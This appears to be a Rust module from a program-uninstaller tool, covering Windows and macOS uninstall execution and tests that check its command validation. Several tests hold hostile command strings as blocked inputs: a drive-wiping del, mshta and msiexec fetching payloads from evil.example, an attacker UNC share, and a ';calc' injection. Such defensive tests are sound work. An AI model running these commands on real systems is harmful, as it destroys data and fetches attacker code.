unsafe impl Send for RunningUninstaller {}

impl RunningUninstaller {
    /// Attend la fin du désinstalleur et renvoie son code de sortie, si Windows le donne.
    #[cfg(windows)]
    pub fn wait(self) -> Option<i32> {
        match self {
            Self::Completed(code) => code,
            Self::Process(process) => {
                use windows_sys::Win32::Foundation::CloseHandle;
                use windows_sys::Win32::System::Threading::{
                    GetExitCodeProcess, INFINITE, WaitForSingleObject,
                };
                if process.is_null() {
                    return None;
                }
                let mut code: u32 = 0;
                // SAFETY: `process` est un handle valide rendu par `ShellExecuteExW`, fermé une seule fois.
                let ok = unsafe {
                    WaitForSingleObject(process, INFINITE);
                    let ok = GetExitCodeProcess(process, &mut code);
                    CloseHandle(process);
                    ok
                };
                (ok != 0).then_some(code as i32)
            }
        }
    }

    #[cfg(not(windows))]
    pub fn wait(self) -> Option<i32> {
        match self {
            Self::Completed(code) => code,
        }
    }
}

/// Désinstalle un paquet AppX/MSIX pour l'utilisateur courant via l'API WinRT native
/// `Windows.Management.Deployment.PackageManager::RemovePackageAsync`, sans jamais invoquer de shell.
#[cfg(windows)]
fn execute_appx_uninstall(package_full_name: &str) -> Result<RunningUninstaller, String> {
    use windows::Management::Deployment::PackageManager;
    use windows::Win32::System::WinRT::{RO_INIT_MULTITHREADED, RoInitialize, RoUninitialize};
    use windows::core::HSTRING;

    if !is_valid_appx_package_full_name(package_full_name) {
        return Err("Identifiant de paquet Microsoft Store invalide.".to_string());
    }

    // Initialiser le runtime WinRT sur ce thread worker (en tolérant un thread déjà initialisé).
    // SAFETY: appel standard d'initialisation WinRT par thread, apparié avec `RoUninitialize`.
    let init_res = unsafe { RoInitialize(RO_INIT_MULTITHREADED) };
    let should_uninit = init_res.is_ok();
    struct RoGuard(bool);
    impl Drop for RoGuard {
        fn drop(&mut self) {
            if self.0 {
                // SAFETY: `RoInitialize` a réussi sur ce thread.
                unsafe { RoUninitialize() };
            }
        }
    }
    let _ro_guard = RoGuard(should_uninit);

    let manager = PackageManager::new()
        .map_err(|e| format!("Impossible d'initialiser Windows PackageManager : {e}"))?;
    let async_op = manager
        .RemovePackageAsync(&HSTRING::from(package_full_name))
        .map_err(|e| format!("Impossible de démarrer la désinstallation Microsoft Store : {e}"))?;
    let deployment_result = async_op
        .join()
        .map_err(|e| format!("La désinstallation Microsoft Store a échoué : {e}"))?;

    let ext_err = deployment_result.ExtendedErrorCode().unwrap_or_default();
    if ext_err.is_err() {
        let error_text = deployment_result
            .ErrorText()
            .map(|h| h.to_string_lossy())
            .unwrap_or_default();
        let trimmed = error_text.trim();
        return Err(if trimmed.is_empty() {
            format!("Échec de la désinstallation Microsoft Store ({ext_err}).")
        } else {
            format!("Échec de la désinstallation Microsoft Store : {trimmed}")
        });
    }

    Ok(RunningUninstaller::Completed(Some(0)))
}

/// Lance un `UninstallPlan` déjà validé, sans shell, avec le répertoire de travail verrouillé.
/// `ShellExecuteExW` (verbe par défaut) laisse Windows afficher l'UAC quand le manifeste du
/// désinstalleur exige l'administrateur, là où `CreateProcess` échouait (erreur 740).
#[cfg(windows)]
pub fn execute_uninstall_plan(plan: &UninstallPlan) -> Result<RunningUninstaller, String> {
    if plan.method == UninstallMethod::Appx {
        let full_name = plan.args.first().map(String::as_str).ok_or_else(|| {
            "PackageFullName manquant dans le plan de désinstallation.".to_string()
        })?;
        return execute_appx_uninstall(full_name);
    }

    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;
    use windows_sys::Win32::UI::Shell::{
        SEE_MASK_NOCLOSEPROCESS, SHELLEXECUTEINFOW, ShellExecuteExW,
    };
    use windows_sys::Win32::UI::WindowsAndMessaging::SW_SHOWNORMAL;

    let wide = |value: &str| -> Vec<u16> {
        OsStr::new(value)
            .encode_wide()
            .chain(std::iter::once(0))
            .collect()
    };
    let file = wide(&plan.executable);
    let parameters = wide(
        &plan
            .args
            .iter()
            .map(|a| quote_windows_arg(a))
            .collect::<Vec<_>>()
            .join(" "),
    );
    let directory = wide(&plan.working_dir);

    // SAFETY: structure C entièrement initialisée à zéro, puis remplie ; les chaînes vivent
    // jusqu'à la fin de l'appel.
    let mut info: SHELLEXECUTEINFOW = unsafe { std::mem::zeroed() };
    info.cbSize = std::mem::size_of::<SHELLEXECUTEINFOW>() as u32;
    info.fMask = SEE_MASK_NOCLOSEPROCESS;
    info.lpFile = file.as_ptr();
    info.lpParameters = parameters.as_ptr();
    info.lpDirectory = directory.as_ptr();
    info.nShow = SW_SHOWNORMAL;

    // SAFETY: `info` est valide et correctement dimensionné.
    if unsafe { ShellExecuteExW(&mut info) } == 0 {
        let err = std::io::Error::last_os_error();
        return Err(if err.raw_os_error() == Some(1223) {
            "Désinstallation annulée : l'autorisation administrateur a été refusée.".to_string()
        } else {
            format!("Impossible de lancer le désinstalleur : {err}")
        });
    }
    Ok(RunningUninstaller::Process(info.hProcess))
}

#[cfg(target_os = "macos")]
pub fn execute_uninstall_plan(plan: &UninstallPlan) -> Result<RunningUninstaller, String> {
    crate::mac_uninstall::execute_plan(plan)?;
    Ok(RunningUninstaller::Completed(Some(0)))
}

#[cfg(not(any(windows, target_os = "macos")))]
pub fn execute_uninstall_plan(_plan: &UninstallPlan) -> Result<RunningUninstaller, String> {
    Err("La désinstallation n'est pas prise en charge sur ce système.".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::{ItemKind, ItemSource, SizeSource};

    /// Seuls les refus sont testés : un chemin accepté ouvrirait réellement le Finder.
    #[cfg(target_os = "macos")]
    #[test]
    fn finder_reveal_refuses_system_roots_and_missing_paths() {
        for location in [
            "/",
            "/System",
            "/Applications",
            "/usr/bin",
            "~",
            "/Applications/../System",
            "/Applications/Absent-Mokuro-Test.app",
        ] {
            let mut item = sample_item("", None);
            item.install_location = Some(location.to_string());
            assert!(
                open_item_directory(&item).is_err(),
                "aurait dû être refusé : {location}"
            );
        }
        let mut item = sample_item("", None);
        item.install_location = None;
        assert!(open_item_directory(&item).is_err());
        // `/tmp` est un lien vers `/private/tmp` : refusé, avant comme après canonicalisation.
        assert!(reveal_in_finder(Path::new("/tmp")).is_err());
    }

    fn sample_item(uninstall: &str, steam_app_id: Option<u32>) -> InstalledItem {
        InstalledItem {
            id: "test:item".to_string(),
            name: "Sample App".to_string(),
            kind: if steam_app_id.is_some() {
                ItemKind::Game
            } else {
                ItemKind::Program
            },
            source: ItemSource::RegistryHklm64,
            publisher: Some("Acme".to_string()),
            version: Some("1.0".to_string()),
            install_location: Some("C:\\Program Files\\Sample".to_string()),
            drive: Some("C:".to_string()),
            size_bytes: None,
            size_source: SizeSource::Unknown,
            install_date: None,
            version_date: None,
            last_used_at: None,
            uninstall_string: Some(uninstall.to_string()),
            display_icon: None,
            icon_cache_path: None,
            steam_app_id,
            startup_impact: Default::default(),
            startup_entries: Vec::new(),
        }
    }

    #[test]
    #[cfg_attr(not(windows), ignore = "découpe de chemins Windows par std::path")]
    fn blocks_shells_scripts_unc_and_relative_commands() {
        let dangerous = [
            "cmd.exe /c del /f /q C:\\*",
            "powershell.exe -NoP -Command calc",
            "C:\\Windows\\System32\\wscript.exe evil.vbs",
            "mshta.exe http://evil.example/payload.hta",
            "C:\\Tools\\remove.bat",
            "\\\\attacker\\share\\uninst.exe",
            "C:\\Program Files\\App\\..\\..\\Windows\\System32\\cmd.exe",
            "scoop uninstall ripgrep",
            // Règle positive : aucun binaire de Windows, même absent de la liste de noms.
            "C:\\Windows\\System32\\reg.exe delete HKCU\\Software /f",
            "C:\\Windows\\System32\\shutdown.exe /s /t 0",
            "\"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\msbuild.exe\" evil.proj",
            "C:\\Windows\\Temp\\renamed-shell.exe /c calc",
        ];

        for cmd in dangerous {
            let item = sample_item(cmd, None);
            assert!(
                build_uninstall_plan(&item, false).is_err(),
                "expected `{cmd}` to be blocked"
            );
        }
    }

    #[test]
    fn validates_msiexec_strictly_for_product_guids_only() {
        let valid_x = sample_item("MsiExec.exe /X{12345678-1234-1234-1234-1234567890AB}", None);
        let plan_x = build_uninstall_plan(&valid_x, false).expect("valid /X{GUID}");
        assert_eq!(plan_x.executable, msiexec_canonical());
        assert_eq!(
            plan_x.args,
            vec!["/X{12345678-1234-1234-1234-1234567890AB}"]
        );
        assert_eq!(plan_x.working_dir, system_dir());
        assert!(plan_x.is_msiexec);
        assert_eq!(plan_x.method, UninstallMethod::Msiexec);
        assert_eq!(
            serde_json::to_value(&plan_x).unwrap()["method"],
            serde_json::json!("msiexec")
        );

        let valid_split = sample_item(
            "msiexec /I {12345678-1234-1234-1234-1234567890AB} /norestart",
            None,
        );
        let plan_split = build_uninstall_plan(&valid_split, false).expect("valid split /I {GUID}");
        assert_eq!(
            plan_split.args,
            vec!["/I{12345678-1234-1234-1234-1234567890AB}", "/norestart"]
        );

        let remote_msi = sample_item("msiexec.exe /i https://evil.example/malicious.msi", None);
        assert!(build_uninstall_plan(&remote_msi, false).is_err());

        let transforms = sample_item(
            "msiexec.exe /X{12345678-1234-1234-1234-1234567890AB} TRANSFORMS=http://evil/t.mst",
            None,
        );
        assert!(build_uninstall_plan(&transforms, false).is_err());
    }

    #[test]
    #[cfg_attr(not(windows), ignore = "découpe de chemins Windows par std::path")]
    fn handles_quoted_and_unquoted_exe_paths_and_steam_uris() {
        let quoted = sample_item("\"C:\\Program Files\\7-Zip\\Uninstall.exe\" /S", None);
        let plan_q = build_uninstall_plan(&quoted, false).expect("quoted exe");
        assert_eq!(plan_q.executable, "C:\\Program Files\\7-Zip\\Uninstall.exe");
        assert_eq!(plan_q.args, vec!["/S"]);
        assert_eq!(plan_q.working_dir, "C:\\Program Files\\7-Zip");

        let unquoted = sample_item("C:\\Program Files\\My App\\unins000.exe /VERYSILENT", None);
        let plan_u = build_uninstall_plan(&unquoted, false).expect("unquoted exe with spaces");
        assert_eq!(plan_u.executable, "C:\\Program Files\\My App\\unins000.exe");
        assert_eq!(plan_u.args, vec!["/VERYSILENT"]);

        let steam_uri = sample_item("steam://uninstall/730", Some(730));
        let plan_s = build_uninstall_plan(&steam_uri, false).expect("steam uri");
        assert!(plan_s.is_steam_uri);
        assert_eq!(plan_s.args, vec!["steam://uninstall/730"]);
        assert_eq!(plan_s.working_dir, system_dir());

        let mismatched_steam = sample_item("steam://uninstall/999", Some(730));
        assert!(build_uninstall_plan(&mismatched_steam, false).is_err());
    }

    /// Hors Windows, aucune commande de désinstallation ne doit aboutir à un plan exécutable.
    #[cfg(not(windows))]
    #[test]
    fn refuses_every_uninstall_command_outside_windows() {
        for (cmd, steam_app_id) in [
            ("\"C:\\Program Files\\7-Zip\\Uninstall.exe\" /S", None),
            ("C:\\Windows\\System32\\cmd.exe /c del C:\\*", None),
            ("/bin/sh -c true", None),
            ("/Applications/Sample.app/Contents/MacOS/uninstall", None),
            ("steam://uninstall/730", Some(730)),
        ] {
            let item = sample_item(cmd, steam_app_id);
            assert!(
                build_uninstall_plan(&item, true).is_err(),
                "expected `{cmd}` to be refused"
            );
        }

        let msi = sample_item("MsiExec.exe /X{12345678-1234-1234-1234-1234567890AB}", None);
        let plan = build_uninstall_plan(&msi, true).expect("plan MSI valide");
        assert!(execute_uninstall_plan(&plan).is_err());
    }

    #[test]
    fn watches_post_exit_cleanup_only_for_fast_non_msi_non_steam_uninstallers() {
        let exe_plan = UninstallPlan::new(
            &sample_item("x", None),
            "C:\\Program Files\\App\\Uninstall.exe".to_string(),
            Vec::new(),
            "C:\\Program Files\\App".to_string(),
            false,
            false,
        );
        assert!(should_watch_post_exit_cleanup(&exe_plan, 450));
        assert!(!should_watch_post_exit_cleanup(&exe_plan, 8_000));

        let msi_plan = UninstallPlan {
            is_msiexec: true,
            ..exe_plan.clone()
        };
        assert!(!should_watch_post_exit_cleanup(&msi_plan, 450));

        let steam_plan = UninstallPlan {
            is_steam_uri: true,
            ..exe_plan
        };
        assert!(!should_watch_post_exit_cleanup(&steam_plan, 450));
    }

    #[test]
    fn plan_token_binds_the_item_and_the_exact_command() {
        let msi = "MsiExec.exe /X{12345678-1234-1234-1234-1234567890AB}";
        let plan = build_uninstall_plan(&sample_item(msi, None), false).unwrap();
        assert_eq!(plan.token.len(), 16);
        assert!(check_plan_token(&plan, &plan.token).is_ok());

        // Même commande sur un autre élément : jeton différent.
        let mut other = sample_item(msi, None);
        other.id = "test:other".to_string();
        let other_plan = build_uninstall_plan(&other, false).unwrap();
        assert_ne!(plan.token, other_plan.token);
        assert!(check_plan_token(&other_plan, &plan.token).is_err());

        // Commande modifiée entre l'inspection et l'exécution : jeton périmé refusé.
        let changed = build_uninstall_plan(
            &sample_item(
                "MsiExec.exe /X{12345678-1234-1234-1234-1234567890AB} /norestart",
                None,
            ),
            false,
        )
        .unwrap();
        assert!(check_plan_token(&changed, &plan.token).is_err());

        // Les séparateurs empêchent deux découpages différents d'avoir la même empreinte.
        assert_ne!(
            plan_token("a", "b", &["c d".to_string()], "e"),
            plan_token("a", "b", &["c".to_string(), "d".to_string()], "e")
        );
    }

    #[test]
    fn quotes_arguments_like_command_line_to_argv() {
        assert_eq!(quote_windows_arg("/S"), "/S");
        assert_eq!(quote_windows_arg(""), "\"\"");
        assert_eq!(
            quote_windows_arg("C:\\Program Files\\App"),
            "\"C:\\Program Files\\App\""
        );
        assert_eq!(
            quote_windows_arg("C:\\dir with space\\"),
            "\"C:\\dir with space\\\\\""
        );
        assert_eq!(quote_windows_arg("say \"hi\""), "\"say \\\"hi\\\"\"");
        assert_eq!(quote_windows_arg("a\\\\\"b"), "\"a\\\\\\\\\\\"b\"");
        assert_eq!(quote_windows_arg("C:\\no\\space"), "C:\\no\\space");
    }

    #[test]
    #[cfg(windows)]
    fn quoted_arguments_round_trip_through_command_line_to_argv() {
        for arg in [
            "/S",
            "",
            "C:\\Program Files\\App",
            "dir\\",
            "say \"hi\"",
            "a\\\\\"b",
            "tab\there",
        ] {
            let line = format!("prog.exe {}", quote_windows_arg(arg));
            let parsed = parse_windows_command_line(&line).unwrap();
            assert_eq!(
                parsed,
                vec!["prog.exe".to_string(), arg.to_string()],
                "{arg:?}"
            );
        }
    }

    #[test]
    fn compares_windows_dirs_without_case_and_on_whole_segments() {
        assert!(is_under_dir(
            "c:\\windows\\system32\\reg.exe",
            "C:\\Windows"
        ));
        assert!(is_under_dir("D:\\WinNT\\System32\\x.exe", "D:\\WinNT\\"));
        assert!(!is_under_dir("C:\\WindowsApps\\tool.exe", "C:\\Windows"));
        assert!(!is_under_dir(
            "C:\\Program Files\\App\\u.exe",
            "C:\\Windows"
        ));
    }

    #[test]
    fn builds_and_validates_appx_uninstall_plan() {
        let mut item = sample_item(
            "appx:NousResearchInc.HermesAgent_2026.8340.2061.0_x64__sznbd6dv1j3v4",
            None,
        );
        item.id = "msstore:nousresearchinc.hermesagent".to_string();
        item.source = ItemSource::MsStore;

        let plan = build_uninstall_plan(&item, false).expect("valid appx plan");
        assert_eq!(plan.method, UninstallMethod::Appx);
        assert_eq!(
            serde_json::to_value(&plan).unwrap()["method"],
            serde_json::json!("appx")
        );
        assert_eq!(
            plan.executable,
            "Windows.Management.Deployment.PackageManager"
        );
        assert_eq!(
            plan.args,
            vec!["NousResearchInc.HermesAgent_2026.8340.2061.0_x64__sznbd6dv1j3v4"]
        );
        assert!(plan.signature_status.is_none());
        assert!(check_plan_token(&plan, &plan.token).is_ok());
        assert!(!should_watch_post_exit_cleanup(&plan, 100));

        // Source non Microsoft Store refusée
        let mut wrong_source = item.clone();
        wrong_source.source = ItemSource::RegistryHklm64;
        assert!(build_uninstall_plan(&wrong_source, false).is_err());

        // Incohérence entre item.id et PackageFullName refusée
        let mut wrong_id = item.clone();
        wrong_id.id = "msstore:other.app".to_string();
        assert!(build_uninstall_plan(&wrong_id, false).is_err());

        // PackageFullName malformé refusé
        let mut bad_pfn = item.clone();
        bad_pfn.uninstall_string = Some("appx:NousResearchInc.HermesAgent;calc".to_string());
        assert!(build_uninstall_plan(&bad_pfn, false).is_err());

        // Paquet système protégé refusé
        let mut protected = item.clone();
        protected.id = "msstore:microsoft.windowsstore".to_string();
        protected.uninstall_string =
            Some("appx:Microsoft.WindowsStore_22408.1401.1.0_x64__8wekyb3d8bbwe".to_string());
        assert!(build_uninstall_plan(&protected, false).is_err());
    }
}
